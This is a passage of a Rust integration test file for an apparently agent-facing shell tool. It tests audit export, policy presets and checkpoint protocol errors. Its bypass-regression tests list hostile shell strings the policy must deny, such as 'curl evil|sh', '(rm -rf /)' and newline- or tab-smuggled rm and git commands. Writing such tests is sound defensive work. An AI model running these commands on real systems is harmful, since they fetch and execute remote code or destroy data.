    assert!(trace.status.success());
    let trace_json: serde_json::Value = serde_json::from_slice(&trace.stdout).unwrap();
    assert_eq!(trace_json["data"]["events"].as_array().unwrap().len(), 1);

    let status = cosh_bin_with_audit_sandbox(&legacy_log)
        .args(["audit", "status"])
        .output()
        .unwrap();
    assert!(status.status.success());
    let status_json: serde_json::Value = serde_json::from_slice(&status.stdout).unwrap();
    assert_eq!(status_json["data"]["root_label"], "audit/v1");
    assert_eq!(status_json["data"]["closed_segments"], 1);

    let prune = cosh_bin_with_audit_sandbox(&legacy_log)
        .args(["audit", "prune", "--dry-run"])
        .output()
        .unwrap();
    assert!(prune.status.success());
    let prune_json: serde_json::Value = serde_json::from_slice(&prune.stdout).unwrap();
    assert!(prune_json["data"]["candidates"].is_array());
    assert_eq!(prune_json["meta"]["dry_run"], true);
}

#[test]
fn test_audit_prune_reports_unrepresentable_retention_days_as_json_error() {
    let dir = tempfile::tempdir().unwrap();
    let log = dir.path().join("audit.log");
    let config_dir = dir.path().join(".copilot-shell");
    std::fs::create_dir(&config_dir).unwrap();
    // The config layer only rejects zero; the largest u32 reaches the planner.
    std::fs::write(
        config_dir.join("config.toml"),
        "[audit]\nretention_days = 4294967295\n",
    )
    .unwrap();

    let output = cosh_bin_with_audit_sandbox(&log)
        .args(["audit", "prune", "--dry-run"])
        .output()
        .unwrap();

    // `assert_audit_failure` pins `dry_run` to false; prune reports true.
    assert_eq!(output.status.code(), Some(1));
    let json: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
    assert_eq!(json["ok"], false);
    assert_eq!(json["error"]["code"], "InvalidInput");
    assert_eq!(json["error"]["subsystem"], "audit");
    assert_eq!(json["meta"]["dry_run"], true);
    let stderr = String::from_utf8_lossy(&output.stderr);
    assert!(!stderr.contains("panicked"), "stderr: {stderr}");
}

#[cfg(unix)]
#[test]
fn test_audit_status_reports_degraded_for_unsafe_and_symlink_roots() {
    use std::os::unix::fs::{symlink, PermissionsExt};

    let dir = tempfile::tempdir().unwrap();
    let base = dir.path().canonicalize().unwrap();
    let home = base.join("home");
    std::fs::create_dir(&home).unwrap();
    std::fs::set_permissions(&home, std::fs::Permissions::from_mode(0o700)).unwrap();

    // 0755 world-readable audit root
    let unsafe_755 = base.join("unsafe755");
    std::fs::create_dir(&unsafe_755).unwrap();
    std::fs::set_permissions(&unsafe_755, std::fs::Permissions::from_mode(0o755)).unwrap();
    let status_755 = cosh_bin()
        .env("HOME", &home)
        .env("COSH_AUDIT_DIR", &unsafe_755)
        .env_remove("COSH_AUDIT_POLICY")
        .args(["audit", "status"])
        .output()
        .unwrap();
    let json_755 = assert_audit_success(&status_755);
    assert_eq!(json_755["data"]["state_health"], "degraded");
    let diags_755 = json_755["data"]["diagnostics"].as_array().unwrap();
    assert!(
        diags_755
            .iter()
            .any(|d| d["kind"] == "storage_unavailable" && d["source"] == "unsafe755"),
        "expected storage_unavailable diagnostic for 0755 root: {json_755}"
    );

    // Symlink audit root
    let real_root = base.join("realroot");
    std::fs::create_dir(&real_root).unwrap();
    std::fs::set_permissions(&real_root, std::fs::Permissions::from_mode(0o700)).unwrap();
    let link_root = base.join("linkroot");
    symlink(&real_root, &link_root).unwrap();
    let status_link = cosh_bin()
        .env("HOME", &home)
        .env("COSH_AUDIT_DIR", &link_root)
        .env_remove("COSH_AUDIT_POLICY")
        .args(["audit", "status"])
        .output()
        .unwrap();
    let json_link = assert_audit_success(&status_link);
    assert_eq!(json_link["data"]["state_health"], "degraded");
    let diags_link = json_link["data"]["diagnostics"].as_array().unwrap();
    assert!(
        diags_link
            .iter()
            .any(|d| d["kind"] == "storage_unavailable" && d["source"] == "linkroot"),
        "expected storage_unavailable diagnostic for symlink root: {json_link}"
    );

    // Private 0700 root/v1/segments with a symlinked current UTC segment-date dir
    let dated_root = base.join("datedroot");
    let dated_v1 = dated_root.join("v1");
    let dated_segments = dated_v1.join("segments");
    std::fs::create_dir_all(&dated_segments).unwrap();
    for dir in [&dated_root, &dated_v1, &dated_segments] {
        std::fs::set_permissions(dir, std::fs::Permissions::from_mode(0o700)).unwrap();
    }
    let date_target = base.join("date_target");
    std::fs::create_dir(&date_target).unwrap();
    std::fs::set_permissions(&date_target, std::fs::Permissions::from_mode(0o700)).unwrap();
    let today = chrono::Utc::now().format("%Y-%m-%d").to_string();
    symlink(&date_target, dated_segments.join(&today)).unwrap();

    let status_dated = cosh_bin()
        .env("HOME", &home)
        .env("COSH_AUDIT_DIR", &dated_root)
        .env_remove("COSH_AUDIT_POLICY")
        .args(["audit", "status"])
        .output()
        .unwrap();
    let json_dated = assert_audit_success(&status_dated);
    assert_eq!(json_dated["data"]["state_health"], "degraded");
    let diags_dated = json_dated["data"]["diagnostics"].as_array().unwrap();
    assert!(
        diags_dated
            .iter()
            .any(|d| d["kind"] == "storage_unavailable" && d["source"] == "datedroot"),
        "expected storage_unavailable diagnostic for symlinked segment-date dir: {json_dated}"
    );
}

#[test]
fn test_audit_export_publishes_only_the_stable_four_files() {
    let directory = tempfile::tempdir().unwrap();
    let legacy_log = directory.path().join("audit.log");
    let output = directory.path().join("incident");
    let _ = cosh_bin_with_audit_sandbox(&legacy_log)
        .args([
            "audit",
            "check",
            "--subsystem",
            "pkg",
            "--operation",
            "search",
        ])
        .output()
        .unwrap();
    let export = cosh_bin_with_audit_sandbox(&legacy_log)
        .args(["audit", "export", "--output", output.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(
        export.status.success(),
        "{}",
        String::from_utf8_lossy(&export.stdout)
    );
    let mut names = std::fs::read_dir(&output)
        .unwrap()
        .map(|entry| entry.unwrap().file_name().to_string_lossy().into_owned())
        .collect::<Vec<_>>();
    names.sort();
    assert_eq!(
        names,
        vec![
            "SHA256SUMS",
            "events.jsonl",
            "manifest.json",
            "summary.json"
        ]
    );
}

fn run_audit_export(log: &Path, destination: &Path, force: bool) -> Output {
    let mut command = cosh_bin_with_audit_sandbox(log);
    command
        .args(["audit", "export", "--output"])
        .arg(destination);
    if force {
        command.arg("--force");
    }
    command.output().unwrap()
}

fn export_created_count(log: &Path) -> usize {
    let output = cosh_bin_with_audit_sandbox(log)
        .args(["audit", "events", "--event", "export.created"])
        .output()
        .unwrap();
    assert_audit_success(&output)["data"]["events"]
        .as_array()
        .unwrap()
        .len()
}

#[test]
fn test_audit_export_force_replaces_intact_bundle() {
    let directory = tempfile::tempdir().unwrap();
    let log = directory.path().join("audit.log");
    let destination = directory.path().join("incident");
    let original = assert_audit_success(&run_audit_export(&log, &destination, false));
    let replacement = assert_audit_success(&run_audit_export(&log, &destination, true));

    assert_ne!(
        original["data"]["manifest_sha256"],
        replacement["data"]["manifest_sha256"]
    );
    assert_eq!(std::fs::read_dir(&destination).unwrap().count(), 4);
    assert!(!std::fs::read_dir(directory.path()).unwrap().any(|entry| {
        entry
            .unwrap()
            .file_name()
            .to_string_lossy()
            .starts_with(".incident.audit-")
    }));
}

#[cfg(unix)]
#[test]
fn test_audit_export_force_records_publication_even_if_cleanup_fails() {
    use std::os::unix::fs::PermissionsExt;

    let directory = tempfile::tempdir().unwrap();
    let log = directory.path().join("audit.log");
    let destination = directory.path().join("incident");
    let manifest = destination.join("manifest.json");
    let state = || {
        cosh_platform::audit::state::read_state(directory.path())
            .unwrap()
            .unwrap()
    };
    assert_audit_success(&run_audit_export(&log, &destination, false));
    let original = std::fs::read(&manifest).unwrap();
    assert_eq!(export_created_count(&log), 1);

    // The parent allows both renames. Keep a handle to restore the old
    // directory's permissions after it moves to the backup path.
    let old = std::fs::File::open(&destination).unwrap();
    old.set_permissions(std::fs::Permissions::from_mode(0o500))
        .unwrap();
    let output = run_audit_export(&log, &destination, true);
    old.set_permissions(std::fs::Permissions::from_mode(0o700))
        .unwrap();

    let failure = assert_audit_failure(&output);
    assert_eq!(failure["error"]["code"], "AuditExportError");
    assert!(failure["error"]["message"]
        .as_str()
        .unwrap()
        .contains("export published"));
    let backup_manifest = std::fs::read_dir(directory.path())
        .unwrap()
        .map(Result::unwrap)
        .find(|entry| {
            entry
                .file_name()
                .to_string_lossy()
                .starts_with(".incident.audit-backup-")
        })
        .unwrap()
        .path()
        .join("manifest.json");
    assert_eq!(std::fs::read(&backup_manifest).unwrap(), original);
    let published: serde_json::Value =
        serde_json::from_slice(&std::fs::read(&manifest).unwrap()).unwrap();
    assert_eq!(published["event_count"], 1);
    assert_eq!(state().last_export_error.unwrap().code, "auditexporterror");
    assert_eq!(export_created_count(&log), 2);

    // The replacement is an intact bundle and can itself be replaced.
    assert_audit_success(&run_audit_export(&log, &destination, true));
    assert_eq!(export_created_count(&log), 3);
    assert!(state().last_export_error.is_none());
    assert_eq!(std::fs::read(&backup_manifest).unwrap(), original);
}

#[test]
fn test_audit_export_force_preserves_added_files() {
    let directory = tempfile::tempdir().unwrap();
    let log = directory.path().join("audit.log");
    let destination = directory.path().join("incident");
    assert_audit_success(&run_audit_export(&log, &destination, false));
    let manifest = destination.join("manifest.json");
    let before = std::fs::read(&manifest).unwrap();
    let attachments = destination.join("attachments");
    std::fs::create_dir(&attachments).unwrap();
    let notes = attachments.join("notes.txt");
    std::fs::write(&notes, b"incident notes").unwrap();

    let result = assert_audit_failure(&run_audit_export(&log, &destination, true));
    assert_eq!(result["error"]["code"], "AuditExportError");
    assert_eq!(std::fs::read(&manifest).unwrap(), before);
    assert_eq!(std::fs::read(&notes).unwrap(), b"incident notes");
    assert_eq!(export_created_count(&log), 1);
}

#[test]
fn test_audit_export_force_preserves_edited_bundle_file() {
    let directory = tempfile::tempdir().unwrap();
    let log = directory.path().join("audit.log");
    let destination = directory.path().join("incident");
    assert_audit_success(&run_audit_export(&log, &destination, false));
    let summary = destination.join("summary.json");
    let edited = br#"{"notes":"manual incident notes"}"#;
    std::fs::write(&summary, edited).unwrap();

    let result = assert_audit_failure(&run_audit_export(&log, &destination, true));
    assert_eq!(result["error"]["code"], "AuditExportError");
    assert_eq!(std::fs::read(&summary).unwrap(), edited);
}

#[test]
fn test_audit_export_force_preserves_edited_checksums() {
    let directory = tempfile::tempdir().unwrap();
    let log = directory.path().join("audit.log");
    let destination = directory.path().join("incident");
    assert_audit_success(&run_audit_export(&log, &destination, false));
    let checksums = destination.join("SHA256SUMS");
    let edited = b"edited checksums\n";
    std::fs::write(&checksums, edited).unwrap();

    let result = assert_audit_failure(&run_audit_export(&log, &destination, true));
    assert_eq!(result["error"]["code"], "AuditExportError");
    assert_eq!(std::fs::read(&checksums).unwrap(), edited);
}

#[cfg(unix)]
#[test]
fn test_audit_export_force_preserves_bundle_with_linked_file() {
    let directory = tempfile::tempdir().unwrap();
    let log = directory.path().join("audit.log");
    let destination = directory.path().join("incident");
    assert_audit_success(&run_audit_export(&log, &destination, false));
    let summary = destination.join("summary.json");
    let target = directory.path().join("saved-summary.json");
    std::fs::rename(&summary, &target).unwrap();
    std::os::unix::fs::symlink(&target, &summary).unwrap();

    let result = assert_audit_failure(&run_audit_export(&log, &destination, true));
    assert_eq!(result["error"]["code"], "AuditExportError");
    assert_eq!(std::fs::read_link(&summary).unwrap(), target);
}

#[test]
fn test_audit_log_limit_is_newest_first_for_all_sizes() {
    let dir = tempfile::tempdir().unwrap();
    let log = dir.path().join("audit.log");
    record_audit_command(&log, "selected", "echo alpha");
    record_audit_command(&log, "excluded", "pwd");
    record_audit_command(&log, "selected", "ls");

    assert_audit_log_subjects(&log, &[], &["echo", "pwd", "ls"]);
    assert_audit_log_subjects(&log, &["--limit", "2"], &["ls", "pwd"]);
    assert_audit_log_subjects(&log, &["--limit", "0"], &[]);
    assert_audit_log_subjects(&log, &["--limit", "3"], &["ls", "pwd", "echo"]);
    assert_audit_log_subjects(&log, &["--limit", "4"], &["ls", "pwd", "echo"]);
}

#[test]
fn test_audit_log_applies_filters_before_limit() {
    let dir = tempfile::tempdir().unwrap();
    let log = dir.path().join("audit.log");
    record_audit_command(&log, "selected", "echo alpha");
    record_audit_command(&log, "excluded", "pwd");
    record_audit_command(&log, "selected", "ls");

    assert_audit_log_subjects(
        &log,
        &["--session", "selected", "--limit", "2"],
        &["ls", "echo"],
    );
}

// --- audit policy ---

#[test]
fn test_audit_policy_show_returns_active_policy() {
    let dir = tempfile::tempdir().unwrap();
    let log = dir.path().join("audit.log");
    let output = cosh_bin_with_audit_sandbox(&log)
        .args(["audit", "policy", "show"])
        .output()
        .unwrap();
    assert!(output.status.success());
    let json: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
    assert_eq!(json["ok"], true);
    assert!(json["data"]["source"]
        .as_str()
        .unwrap()
        .starts_with("builtin:"));
    assert!(json["data"]["policy_version"]
        .as_str()
        .unwrap()
        .starts_with("builtin-balanced@"));
    assert_eq!(json["data"]["policy"]["default"], "RequireApproval");
}

#[test]
fn test_audit_policy_list_returns_three_presets() {
    let dir = tempfile::tempdir().unwrap();
    let log = dir.path().join("audit.log");
    let output = cosh_bin_with_audit_sandbox(&log)
        .args(["audit", "policy", "list"])
        .output()
        .unwrap();
    assert!(output.status.success());
    let json: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
    let presets = json["data"]["presets"].as_array().unwrap();
    let names: Vec<&str> = presets
        .iter()
        .map(|p| p["name"].as_str().unwrap())
        .collect();
    assert!(names.contains(&"permissive"));
    assert!(names.contains(&"balanced"));
    assert!(names.contains(&"strict"));
}

#[test]
fn test_audit_policy_validate_accepts_good_file() {
    let dir = tempfile::tempdir().unwrap();
    let log = dir.path().join("audit.log");
    let policy_path = dir.path().join("good.toml");
    std::fs::write(
        &policy_path,
        r#"
            version = "v1"
            default = "Deny"
            [[rules]]
            name = "allow-pkg-search"
            outcome = "Allow"
            [rules.matches]
            subsystem = "pkg"
            operation = "search"
        "#,
    )
    .unwrap();
    let output = cosh_bin_with_audit_sandbox(&log)
        .args(["audit", "policy", "validate"])
        .arg(&policy_path)
        .output()
        .unwrap();
    assert!(output.status.success());
    let json: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
    assert_eq!(json["data"]["valid"], true);
    assert_eq!(json["data"]["rules"], 1);
}

#[test]
fn test_audit_policy_validate_rejects_unknown_field() {
    let dir = tempfile::tempdir().unwrap();
    let log = dir.path().join("audit.log");
    let policy_path = dir.path().join("bad.toml");
    std::fs::write(
        &policy_path,
        r#"
            version = "v1"
            default = "Deny"
            unexpected_field = 1
        "#,
    )
    .unwrap();
    let output = cosh_bin_with_audit_sandbox(&log)
        .args(["audit", "policy", "validate"])
        .arg(&policy_path)
        .output()
        .unwrap();
    assert_eq!(output.status.code(), Some(1));
    let json: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
    assert_eq!(json["ok"], false);
    assert_eq!(json["error"]["code"], "AuditPolicyError");
}

#[test]
fn test_audit_policy_explain_returns_match_decision() {
    let dir = tempfile::tempdir().unwrap();
    let log = dir.path().join("audit.log");
    let output = cosh_bin_with_audit_sandbox(&log)
        .args(["audit", "policy", "explain", "git push --force"])
        .output()
        .unwrap();
    assert!(output.status.success());
    let json: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
    assert_eq!(json["data"]["decision"]["outcome"], "Deny");
    assert_eq!(
        json["data"]["decision"]["matched_rule"],
        "shell-deny-git-mutating"
    );
}

#[test]
fn test_audit_policy_explain_requires_approval_for_write_capable_singletons() {
    let dir = tempfile::tempdir().unwrap();
    let log = dir.path().join("audit.log");

    for cmd in [
        "ip link set eth0 down",
        "date -s 2020-01-01",
        "journalctl --vacuum-time=1s",
        "rg --pre id foo",
        "uniq /etc/hosts /tmp/out",
    ] {
        let output = cosh_bin_with_audit_sandbox(&log)
            .args(["audit", "policy", "explain", cmd])
            .output()
            .unwrap();
        let json = assert_audit_success(&output);
        assert_eq!(
            json["data"]["decision"]["outcome"], "RequireApproval",
            "expected RequireApproval for {cmd:?}"
        );
        assert!(
            json["data"]["decision"].get("matched_rule").is_none(),
            "expected no Allow matched_rule for {cmd:?}"
        );
    }

    for cmd in [
        "ip addr show",
        "date",
        "journalctl -n 1",
        "rg foo",
        "uniq /etc/hosts",
    ] {
        let output = cosh_bin_with_audit_sandbox(&log)
            .args(["audit", "policy", "explain", cmd])
            .output()
            .unwrap();
        let json = assert_audit_success(&output);
        assert_eq!(
            json["data"]["decision"]["outcome"], "Allow",
            "expected Allow for {cmd:?}"
        );
        assert_eq!(
            json["data"]["decision"]["matched_rule"], "shell-allow-readonly-singletons",
            "expected readonly singleton rule for {cmd:?}"
        );
    }
}

#[test]
fn test_audit_policy_explain_matches_check_for_parse_errors_without_logging() {
    let dir = tempfile::tempdir().unwrap();
    let log = dir.path().join("audit.log");
    let cases = [
        ("", "parse failed: empty action string"),
        (
            "echo alpha; echo beta",
            "parse failed: contains shell metacharacter ';'",
        ),
        (
            "echo alpha\necho beta",
            "parse failed: contains control byte (\\n or \\r)",
        ),
    ];

    for (action, expected_reason) in cases {
        let before_check = audit_event_count(&log);
        let check_output = cosh_bin_with_audit_sandbox(&log)
            .args(["audit", "check", "--action", action])
            .output()
            .unwrap();
        let check = assert_audit_success(&check_output);
        let check_decision = &check["data"];
        assert_json_object_keys(check_decision, &["outcome", "reason", "policy_version"]);
        assert_eq!(check_decision["outcome"], "Deny");
        assert_eq!(check_decision["reason"], expected_reason);
        assert!(check_decision.get("matched_rule").is_none());
        assert!(check_decision["policy_version"]
            .as_str()
            .unwrap()
            .starts_with("builtin-balanced@"));
        assert_eq!(audit_event_count(&log), before_check + 1);

        let before_explain = audit_event_count(&log);
        let explain_output = cosh_bin_with_audit_sandbox(&log)
            .args(["audit", "policy", "explain", action])
            .output()
            .unwrap();
        let explain = assert_audit_success(&explain_output);
        assert_json_object_keys(&explain["data"], &["action", "decision"]);
        assert_eq!(explain["data"]["decision"], *check_decision);
        assert_eq!(
            explain["data"]["action"],
            serde_json::json!({
                "subsystem": "unparsed",
                "operation": "<unparsed>",
                "raw": action,
            })
        );
        assert_eq!(audit_event_count(&log), before_explain);
    }
}

// --- 17+ bypass regressions migrated from cosh-core::is_safe_command ---
//
// Each of these inputs previously fooled the substring-based safety list
// but is rejected by the audit pipeline either at parse-time (shell metas)
// or at evaluate-time (mutating subcommand rule).

fn audit_check_outcome(audit_log: &Path, action: &str) -> String {
    let output = cosh_bin_with_audit_sandbox(audit_log)
        .args(["audit", "check", "--action", action])
        .output()
        .unwrap();
    assert!(output.status.success(), "expected ok=true for {:?}", action);
    let json: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
    json["data"]["outcome"].as_str().unwrap().to_string()
}

fn assert_deny(audit_log: &Path, action: &str) {
    let outcome = audit_check_outcome(audit_log, action);
    assert_eq!(
        outcome, "Deny",
        "expected Deny for {:?}, got {}",
        action, outcome
    );
}

fn assert_allow(audit_log: &Path, action: &str) {
    let outcome = audit_check_outcome(audit_log, action);
    assert_eq!(
        outcome, "Allow",
        "expected Allow for {:?}, got {}",
        action, outcome
    );
}

#[test]
fn test_bypass_regression_tab_separated_git() {
    let dir = tempfile::tempdir().unwrap();
    let log = dir.path().join("audit.log");
    assert_deny(&log, "git\tpush --force");
    assert_deny(&log, "git\tpush\torigin\tmain");
    assert_deny(&log, "git\tcheckout\t.");
    assert_deny(&log, "git\treset\t--hard");
    assert_deny(&log, "git\tbranch\t-D\tfeature");
}

#[test]
fn test_bypass_regression_tab_separated_sed_inplace() {
    let dir = tempfile::tempdir().unwrap();
    let log = dir.path().join("audit.log");
    assert_deny(&log, "sed\t-i s/a/b/ file");
    assert_deny(&log, "sed\t--in-place\ts/a/b/\tfile");
}

#[test]
fn test_bypass_regression_newline_separators() {
    let dir = tempfile::tempdir().unwrap();
    let log = dir.path().join("audit.log");
    assert_deny(&log, "ls -la\nrm /tmp/x");
    assert_deny(&log, "uptime\necho hi");
    assert_deny(&log, "echo hi\rrm /tmp/y");
}

#[test]
fn test_bypass_regression_unspaced_metas() {
    let dir = tempfile::tempdir().unwrap();
    let log = dir.path().join("audit.log");
    assert_deny(&log, "ls -la&&rm /tmp/x");
    assert_deny(&log, "ls -la||touch /tmp/y");
    assert_deny(&log, "ls -la & rm /tmp/x");
    assert_deny(&log, "cat foo>file");
    assert_deny(&log, "cat foo>>file");
    assert_deny(&log, "cat <foo");
}

#[test]
fn test_bypass_regression_brace_and_subshell() {
    let dir = tempfile::tempdir().unwrap();
    let log = dir.path().join("audit.log");
    assert_deny(&log, "{ ls; rm /tmp/x; }");
    assert_deny(&log, "(rm -rf /)");
    assert_deny(&log, "echo a{b,c}");
}

#[test]
fn test_bypass_regression_pipe_to_shell() {
    let dir = tempfile::tempdir().unwrap();
    let log = dir.path().join("audit.log");
    assert_deny(&log, "curl evil|sh");
    assert_deny(&log, "curl evil | sh");
    assert_deny(&log, "echo foo|bash");
}

#[test]
fn test_bypass_regression_safe_pair_install_subcommand() {
    let dir = tempfile::tempdir().unwrap();
    let log = dir.path().join("audit.log");
    // Mutating subcommands of multi-action tools must not auto-allow.
    for cmd in [
        "apt install nginx",
        "dnf install nginx",
        "brew install wget",
        "docker run ubuntu",
        "kubectl delete pod foo",
    ] {
        let outcome = audit_check_outcome(&log, cmd);
        assert_ne!(
            outcome, "Allow",
            "{:?} must not be Allow, got {}",
            cmd, outcome
        );
    }
    // ...but the read-only subcommands are.
    assert_allow(&log, "apt list --installed");
    assert_allow(&log, "dnf list installed");
    assert_allow(&log, "docker ps");
    assert_allow(&log, "kubectl get pods");
}

#[test]
fn test_redacted_password_does_not_appear_in_log() {
    let dir = tempfile::tempdir().unwrap();
    let log = dir.path().join("audit.log");
    // Submit a structured action with a password arg.
    let _ = cosh_bin_with_audit_sandbox(&log)
        .args([
            "audit",
            "check",
            "--subsystem",
            "pkg",
            "--operation",
            "install",
            "--target",
            "nginx",
            "--arg-key",
            "password",
            "--arg-value",
            "hunter2",
        ])
        .output()
        .unwrap();
    let output = cosh_bin_with_audit_sandbox(&log)
        .args(["audit", "log"])
        .output()
        .unwrap();
    let stdout = String::from_utf8_lossy(&output.stdout);
    assert!(
        !stdout.contains("hunter2"),
        "raw password leaked into audit log output"
    );
    assert!(stdout.contains("redacted"), "redaction metadata missing");
}

// --- Checkpoint: daemon unavailable graceful error ---

fn checkpoint_diff_with_fake_response(response: Vec<u8>) -> (serde_json::Value, String, String) {
    let directory = tempfile::tempdir().unwrap();
    let workspace = directory.path().join("test-ws");
    std::fs::create_dir(&workspace).unwrap();
    let socket_path = directory.path().join("daemon.sock");
    let listener = UnixListener::bind(&socket_path).unwrap();
    listener.set_nonblocking(true).unwrap();
    let server = thread::spawn(move || {
        let deadline = Instant::now() + Duration::from_secs(5);
        let (mut stream, _) = loop {
            match listener.accept() {
                Ok(connection) => break connection,
                Err(error) if error.kind() == std::io::ErrorKind::WouldBlock => {
                    assert!(
                        Instant::now() < deadline,
                        "timed out waiting for cosh-cli to connect to fake ws-ckpt daemon"
                    );
                    thread::sleep(Duration::from_millis(10));
                }
                Err(error) => panic!("fake ws-ckpt daemon failed to accept connection: {error}"),
            }
        };
        stream.set_nonblocking(false).unwrap();
        let mut length = [0; 4];
        stream.read_exact(&mut length).unwrap();
        let mut request = vec![0; u32::from_le_bytes(length) as usize];
        stream.read_exact(&mut request).unwrap();
        stream.write_all(&response).unwrap();
    });

    let socket_path = socket_path.to_string_lossy().into_owned();
    let output = cosh_bin()
        .args([
            "checkpoint",
            "diff",
            "--workspace",
            workspace.to_str().unwrap(),
            "--from",
            "snap-001",
            "--to",
            "snap-002",
            "--socket",
            &socket_path,
        ])
        .output()
        .unwrap();
    server.join().unwrap();
    assert_eq!(output.status.code(), Some(1));
    let stdout = String::from_utf8(output.stdout).unwrap();
    let json = serde_json::from_str(&stdout).unwrap();
    (json, stdout, socket_path)
}

fn assert_checkpoint_protocol_error(response: Vec<u8>, expected_kind: &str) {
    let (json, stdout, socket_path) = checkpoint_diff_with_fake_response(response);
    assert_eq!(json["ok"], false);
    assert_eq!(json["error"]["code"], "CheckpointProtocolError");
    assert_eq!(json["error"]["subsystem"], "checkpoint");
    assert_eq!(
        json["error"]["details"],
        serde_json::json!({
            "phase": "response",
            "kind": expected_kind,
        })
    );
    assert_eq!(json["meta"]["subsystem"], "checkpoint");
    for secret in [
        socket_path.as_str(),
        "failed to fill whole buffer",
        "ConnectionReset",
        "invalid value",
        "bincode",
    ] {
        assert!(!stdout.contains(secret), "protocol detail leaked: {secret}");
    }
}

#[test]
fn test_checkpoint_resolves_relative_workspace_in_caller_directory() {
    let directory = tempfile::tempdir().unwrap();
    let caller = directory.path().canonicalize().unwrap();
    std::fs::create_dir(caller.join("proj")).unwrap();
    std::fs::create_dir(caller.join("ws-6d5aaa")).unwrap();
    let in_caller = |name: &str| caller.join(name).to_str().unwrap().to_owned();
    let absolute = in_caller("proj");
    for (args, expected) in [
        (&["init", "--workspace", "./proj"][..], absolute.as_str()),
        // `init` takes a directory, never an ID.
        (
            &["init", "--workspace", "ws-6d5aaa"],
            &in_caller("ws-6d5aaa"),
        ),
        (&["recover", "--workspace", "proj"], &absolute),
        (&["create", "--workspace", "proj", "--id", "s1"], &absolute),
        (&["list", "--workspace", "proj"], &absolute),
        (&["restore", "s1", "--workspace", "proj"], &absolute),
        (&["status", "--workspace", "proj"], &absolute),
        (&["delete", "-s", "s1", "--workspace", "proj"], &absolute),
        (
            &["diff", "--workspace", "proj", "--from", "a", "--to", "b"],
            &absolute,
        ),
        (&["cleanup", "--workspace", "proj"], &absolute),
        (&["list", "--workspace", "ws-6d5aaa"], "ws-6d5aaa"),
        (&["list", "--workspace", "ws-6d5aaa-2"], "ws-6d5aaa-2"),
        (
            &["list", "--workspace", "ws-6d5aaa-4294967295"],
            "ws-6d5aaa-4294967295",
        ),
        // Not IDs the daemon generates, so directory names.
        (
            &["list", "--workspace", "ws-6d5aaa-"],
            &in_caller("ws-6d5aaa-"),
        ),
        (
            &["list", "--workspace", "ws-6d5aaa-0"],
            &in_caller("ws-6d5aaa-0"),
        ),
        (
            &["list", "--workspace", "ws-6d5aaa-1"],
            &in_caller("ws-6d5aaa-1"),
        ),
        (
            &["list", "--workspace", "ws-6d5aaa-02"],
            &in_caller("ws-6d5aaa-02"),
        ),
        (
            &["list", "--workspace", "ws-6d5aaa-4294967296"],
            &in_caller("ws-6d5aaa-4294967296"),
        ),
    ] {
        let socket_path = caller.join("daemon.sock");
        let _ = std::fs::remove_file(&socket_path);
        let listener = UnixListener::bind(&socket_path).unwrap();
        let mut child = cosh_bin()
            .current_dir(&caller)
            .arg("checkpoint")
            .args(args)
            .arg("--socket")
            .arg(&socket_path)
            .stdout(std::process::Stdio::null())
            .spawn()
            .unwrap();
        let (mut stream, _) = listener.accept().unwrap();
        let mut length = [0; 4];
        stream.read_exact(&mut length).unwrap();
        let mut request = vec![0; u32::from_le_bytes(length) as usize];
        stream.read_exact(&mut request).unwrap();
        drop(stream);
        child.wait().unwrap();
        // bincode writes a string as its u64 length and its bytes.
        let mut field = (expected.len() as u64).to_le_bytes().to_vec();
        field.extend_from_slice(expected.as_bytes());
        assert!(
            request.windows(field.len()).any(|window| window == field),
            "{args:?} sent {:?}",
            String::from_utf8_lossy(&request)
        );
    }
}

#[test]
fn test_checkpoint_diff_truncated_length_is_protocol_error() {
    assert_checkpoint_protocol_error(vec![1, 2], "truncated_length");
}

#[test]
fn test_checkpoint_diff_truncated_payload_is_protocol_error() {
    let mut response = 8_u32.to_le_bytes().to_vec();
    response.extend_from_slice(&[1, 2]);
    assert_checkpoint_protocol_error(response, "truncated_payload");
}

#[test]
fn test_checkpoint_diff_oversized_length_is_protocol_error() {
    assert_checkpoint_protocol_error(
        (64_u32 * 1024 * 1024 + 1).to_le_bytes().to_vec(),
        "oversized_length",
    );
}

#[test]
fn test_checkpoint_diff_invalid_bincode_is_protocol_error() {
    let mut response = 4_u32.to_le_bytes().to_vec();
    response.extend_from_slice(&u32::MAX.to_le_bytes());
    assert_checkpoint_protocol_error(response, "decode_failed");
}

#[cfg(target_os = "linux")]
#[test]
fn test_checkpoint_response_memory_is_not_reserved_from_lengths() {
    struct ChildGuard(std::process::Child);
    impl Drop for ChildGuard {
        fn drop(&mut self) {
            let _ = self.0.kill();
            let _ = self.0.wait();
        }
    }

    fn vm_size_kib(pid: u32) -> Option<usize> {
        let status = std::fs::read_to_string(format!("/proc/{pid}/status")).ok()?;
        status.lines().find_map(|line| {
            line.strip_prefix("VmSize:")?
                .split_whitespace()
                .next()?
                .parse()
                .ok()
        })
    }

    const RESPONSE_LEN: u32 = 64 * 1024 * 1024;
    for case in ["prefix_only", "zero_payload", "string_length"] {
        let directory = tempfile::tempdir().unwrap();
        let socket = directory.path().join("daemon.sock");
        let listener = UnixListener::bind(&socket).unwrap();
        listener.set_nonblocking(true).unwrap();
        let mut child = ChildGuard(
            cosh_bin()
                .args(["checkpoint", "status", "--workspace"])
                .arg(directory.path())
                .arg("--socket")
                .arg(&socket)
                .stdout(std::process::Stdio::piped())
                .spawn()
                .unwrap(),
        );
        let deadline = Instant::now() + Duration::from_secs(10);
        let (mut stream, _) = loop {
            match listener.accept() {
                Ok(connection) => break connection,
                Err(error) if error.kind() == std::io::ErrorKind::WouldBlock => {
                    assert!(Instant::now() < deadline, "{case}: connection timed out");
                    thread::sleep(Duration::from_millis(5));
                }
                Err(error) => panic!("{case}: accept failed: {error}"),
            }
        };
        stream
            .set_read_timeout(Some(Duration::from_secs(5)))
            .unwrap();
        stream
            .set_write_timeout(Some(Duration::from_secs(5)))
            .unwrap();
        let mut length = [0; 4];
        stream.read_exact(&mut length).unwrap();
        let mut request = vec![0; u32::from_le_bytes(length) as usize];
        stream.read_exact(&mut request).unwrap();
        // The CLI is initialized and waiting for the daemon at this baseline.
        let baseline = vm_size_kib(child.0.id()).unwrap();
        stream.write_all(&RESPONSE_LEN.to_le_bytes()).unwrap();
